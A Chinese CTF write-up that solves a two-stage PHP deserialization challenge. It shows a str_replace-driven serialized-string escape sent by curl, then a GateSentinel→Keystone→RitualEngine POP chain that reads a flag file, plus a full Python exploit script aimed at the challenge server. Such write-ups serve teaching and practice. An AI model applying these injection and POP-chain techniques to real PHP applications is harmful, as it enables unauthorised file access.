# 数字古墓

这题是一个两阶段的 PHP 反序列化题。第一阶段利用 `str_replace` 造成的序列化字符串逃逸拿到后续文件名，第二阶段再构造 POP 链，把这个文件名送进受限文件读取函数里，最终读出 flag。

最终 flag：

```text
ISCC{ankh_rune_sigma_47x_decrypted}
```

## 入口观察

打开题目首页后可以看到两个阶段入口：`符文试炼` 和 `觉醒机关`。页面文案里提到“吞噬字符”“对象守卫”“变量铭文”和“机关链条”，基本可以判断前半段和字符串替换/序列化有关，后半段是 PHP 魔术方法 POP 链。

![入口页面](https://img.meituan.net/poiugc/7834bd8acb87248d252ff10fef4f64a6228392.png)

第一阶段按钮在前端被禁用，但这只是页面限制，直接访问路由即可：

```text
http://39.105.213.28:10026/rune_trial.php
```

页面直接用 `highlight_file(__FILE__)` 显示源码，因此先从源码下手。

## 第一阶段：从字符替换到序列化逃逸

`rune_trial.php` 里关键类是 `nameA`：

```php
class nameA {
    public $x;
    public $y;

    public function __construct($a, $b) {
        $this->x = $a;
        $this->y = $b;
    }

    public function __wakeup() {
        if ($this->y === 'admin123') {
            include('relic_manifest.php');
            echo "成功！文件名: " . $filename;
        }
    }
}
```

只有反序列化后的 `$this->y === 'admin123'` 时，才会 include `relic_manifest.php` 并输出后续文件名。继续看输入处理：

```php
function p2($i) {
    $key = "bnhpjowd";
    $search = '';
    for ($j = 0; $j < strlen($key); $j++) {
        $search .= chr(ord($key[$j]) - 1);
    }
    $replace = 'iscc';
    return str_replace($search, $replace, $i);
}

if (isset($_GET['d']) && isset($_GET['p'])) {
    $input = $_GET['d'];
    $passwd = $_GET['p'];
    if (strpos($input, 'amgoinvc') === false) {
        die('invalid input');
    }
    $obj = new nameA($input, $passwd);
    $ser = serialize($obj);
    $result = p1($ser);
    unserialize($result);
}
```

这里 `$key = "bnhpjowd"` 每个字符减 1 后正好是：

```text
amgoinvc
```

也就是说，程序会在对象已经 `serialize()` 之后，把序列化字符串里的 `amgoinvc` 替换成 `iscc`。

关键点在于：

```text
amgoinvc 长度 8
iscc     长度 4
```

每替换一次，实际字符串内容就缩短 4 字节，但 PHP 序列化格式里的 `s:length:"..."` 长度字段不会重新计算。这就可以让后面的内容“逃逸”出原本的字符串边界，被当作新的序列化字段解析。

程序正常生成的对象大致是：

```text
O:5:"nameA":2:{s:1:"x";s:<len_d>:"...";s:1:"y";s:<len_p>:"...";}
```

我希望前面的 `x` 字符串因为替换缩短后，把原本属于结构的一段内容吞进去，然后让 `p` 里的内容逃逸出来，重新伪造一个 `y`：

```text
";s:1:"y";s:8:"admin123";}
```

需要计算缩短量。原始结构中，在 `x` 字符串结束之后、`p` 内容开始之前有这段：

```text
";s:1:"y";s:30:"
```

长度是 16 字节。如果在 `p` 前面补 4 个无意义字符，就能凑满 20 字节：

```text
";s:1:"y";s:30:"AAAA
```

所以只要让 `d` 里出现 5 次 `amgoinvc`，总缩短量就是：

```text
5 * (8 - 4) = 20
```

于是构造：

```text
d = amgoinvcamgoinvcamgoinvcamgoinvcamgoinvc
p = AAAA";s:1:"y";s:8:"admin123";}
```

发送请求：

```bash
curl 'http://39.105.213.28:10026/rune_trial.php?d=amgoinvcamgoinvcamgoinvcamgoinvcamgoinvc&p=AAAA%22%3Bs%3A1%3A%22y%22%3Bs%3A8%3A%22admin123%22%3B%7D'
```

页面返回：

![第一阶段成功](https://img.meituan.net/poiugc/01a333c58804e34af429852a037af3a22410010.png)

拿到第二阶段要读取的文件名：

```text
W3f82KD9.txt
```

到这里第一阶段闭环了：字符替换导致长度差，长度差让 `p` 中伪造的 `y=admin123` 逃逸出来，`__wakeup()` 条件成立，输出后续文件名。

## 第二阶段：构造对象链读取文件

接着看第二阶段：

```text
http://39.105.213.28:10026/mechanism_chamber.php
```

这部分同样直接展示源码。入口很明确：如果 POST 里有 `data`，就对它进行反序列化。

```php
if (isset($_POST['data'])) {
    $input = $_POST['data'];
    $allowed = [
        'Chronicler',
        'RuneScribe',
        'RitualEngine',
        'GateSentinel',
        'Keystone',
    ];
    $data = @unserialize($input, ['allowed_classes' => $allowed]);
}
```

因为限制了 `allowed_classes`，只能在这几个类里找链。真正能读文件的函数在 `RitualEngine::run()`：

```php
public function run($file = null) {
    $baseDir = __DIR__;
    $name = $file ?: $this->target;
    if (!$name) {
        return;
    }
    if (!preg_match('/^[A-Za-z0-9_-]+\.txt$/', $name)) {
        return;
    }
    $path = $baseDir . DIRECTORY_SEPARATOR . $name;
    $real = realpath($path);
    if ($real === false) {
        return;
    }
    if (strpos($real, $baseDir . DIRECTORY_SEPARATOR) !== 0) {
        return;
    }
    if (@is_file($real) && @filesize($real) < 2048) {
        @highlight_file($real);
    }
}
```

这个函数虽然做了路径限制，但第一阶段给出的 `W3f82KD9.txt` 满足正则：

```text
/^[A-Za-z0-9_-]+\.txt$/
```

所以第二阶段的目标不是绕路径，而是想办法调用：

```php
RitualEngine::run('W3f82KD9.txt')
```

`RitualEngine` 本身有 `__invoke()`，可以作为可调用对象被触发：

```php
public function __invoke() {
    if (empty($this->callback)) {
        return;
    }

    $action = @unserialize($this->callback);
    if (!is_array($action) || count($action) !== 2) {
        return;
    }

    [$obj, $method] = $action;
    if (!($obj instanceof self)) {
        return;
    }
    if (!is_string($method)) {
        return;
    }

    $map = [
        'view' => 'run',
    ];

    if (!isset($map[$method])) {
        return;
    }

    $real = $map[$method];
    $obj->$real();
}
```

这里能把 `view` 映射成 `run`，并调用 `$obj->run()`。因此可以在 `callback` 里塞一个二次序列化的数组：

```text
[RitualEngine(target = "W3f82KD9.txt"), "view"]
```

这样一旦进入 `__invoke()`，就会调用目标对象的 `run()`，从它的 `$target` 里取文件名。

接下来要解决的问题是：怎么触发 `RitualEngine::__invoke()`？

`Keystone::__get()` 里有一个很明显的调用点：

```php
class Keystone {
    public $center;

    public function __get($name) {
        $processor = $this->center;

        if (!is_object($processor)) {
            return null;
        }

        $safeClasses = ['RitualEngine', 'GateSentinel', 'RuneScribe', 'Chronicler', 'Keystone'];
        if (!in_array(get_class($processor), $safeClasses, true)) {
            return null;
        }

        if (is_callable($processor)) {
            return $processor();
        }

        return null;
    }
}
```

只要访问 `Keystone` 上不存在的属性，并让 `$center` 是 `RitualEngine` 对象，就会执行：

```php
$processor();
```

也就是触发 `RitualEngine::__invoke()`。

再往前看，`GateSentinel::__toString()` 正好会访问某个对象的 `object` 属性：

```php
class GateSentinel {
    public $object;
    public $tool;

    public function __toString() {
        if (isset($this->tool['blade'])) {
            $this->tool['blade']->object;
        }
        return "GateSentinel";
    }

    public function __wakeup() {
        if (preg_match("/\.\.|flag|etc/i", $this->object)) {
            $this->object = "index.html";
        }
    }
}
```

如果令：

```text
GateSentinel::$tool['blade'] = Keystone 对象
```

那么执行 `GateSentinel::__toString()` 时会访问：

```php
$keystone->object
```

`object` 不是 `Keystone` 的已有属性，于是进入 `Keystone::__get()`。

最后还差触发 `GateSentinel::__toString()`。同一个类的 `__wakeup()` 里有：

```php
preg_match("/\.\.|flag|etc/i", $this->object)
```

如果 `$this->object` 是一个对象，`preg_match()` 会尝试把它当字符串处理，从而触发这个对象的 `__toString()`。

所以完整链条可以这样搭：

```text
外层 GateSentinel::__wakeup()
  -> preg_match($this->object)
  -> 把内层 GateSentinel 当字符串，触发内层 GateSentinel::__toString()
  -> 访问 $this->tool['blade']->object
  -> 触发 Keystone::__get('object')
  -> Keystone::$center 是 RitualEngine，且 RitualEngine 可调用
  -> 触发 RitualEngine::__invoke()
  -> callback 二次反序列化得到 [RitualEngine(target=W3f82KD9.txt), 'view']
  -> view 映射到 run
  -> RitualEngine::run()
  -> highlight_file(W3f82KD9.txt)
```

## 最终 payload

手写长序列化字符串容易算错长度，所以用一个小脚本生成。脚本不是单纯为了复现，而是把上面对象关系按 PHP 序列化格式拼出来：

```python
#!/usr/bin/env python3
import re
import requests

BASE = "http://39.105.213.28:10026"


def s(value):
    if value is None:
        return "N;"
    return f's:{len(value.encode())}:"{value}";'


def arr(items):
    body = []
    for key, value in items:
        if isinstance(key, int):
            body.append(f"i:{key};")
        else:
            body.append(s(key))
        body.append(value)
    return f"a:{len(items)}:{{{''.join(body)}}}"


def obj(name, props):
    body = "".join(s(k) + v for k, v in props.items())
    return f'O:{len(name)}:"{name}":{len(props)}:{{{body}}}'


def get_filename():
    params = {
        "d": "amgoinvc" * 5,
        "p": 'AAAA";s:1:"y";s:8:"admin123";}',
    }
    r = requests.get(f"{BASE}/rune_trial.php", params=params, timeout=10)
    r.raise_for_status()
    m = re.search(r"文件名:\s*([A-Za-z0-9_-]+\.txt)", r.text)
    if not m:
        raise RuntimeError("filename not found")
    return m.group(1)


def build_payload(filename):
    # 真正负责读取文件的对象。
    engine2 = obj("RitualEngine", {
        "target": s(filename),
        "callback": s(None),
    })

    # __invoke() 会反序列化 callback，然后把 view 映射到 run。
    callback = arr([(0, engine2), (1, s("view"))])
    engine1 = obj("RitualEngine", {
        "target": s(None),
        "callback": s(callback),
    })

    # Keystone::__get() 负责调用 engine1。
    key = obj("Keystone", {
        "center": engine1,
    })

    # 内层 GateSentinel::__toString() 负责访问 key->object。
    inner = obj("GateSentinel", {
        "object": s("start.html"),
        "tool": arr([("blade", key)]),
    })

    # 外层 GateSentinel::__wakeup() 负责把 inner 当字符串处理。
    outer = obj("GateSentinel", {
        "object": inner,
        "tool": s(None),
    })
    return outer


filename = get_filename()
payload = build_payload(filename)
r = requests.post(f"{BASE}/mechanism_chamber.php", data={"data": payload}, timeout=10)
print(re.search(r"ISCC\{[^}]+\}", r.text).group(0))
```

运行后返回：

```text
ISCC{ankh_rune_sigma_47x_decrypted}
```

页面中也能看到最终读取结果：

![第二阶段读取 flag](https://img.meituan.net/poiugc/65780da49fa1779a608ce112630b313086033.png)

## Flag

```text
ISCC{ankh_rune_sigma_47x_decrypted}
```

## 小结

这题的关键是两段逻辑要连起来看。第一阶段不是为了直接拿 flag，而是利用替换前后长度差，让序列化字符串逃逸出一个新的 `y` 属性，从而拿到随机文件名。第二阶段也不是任意文件读，而是先用第一阶段得到的合法 `.txt` 文件名绕开 `run()` 的文件名限制，再通过 `GateSentinel -> Keystone -> RitualEngine` 的魔术方法链把读取动作触发出来。
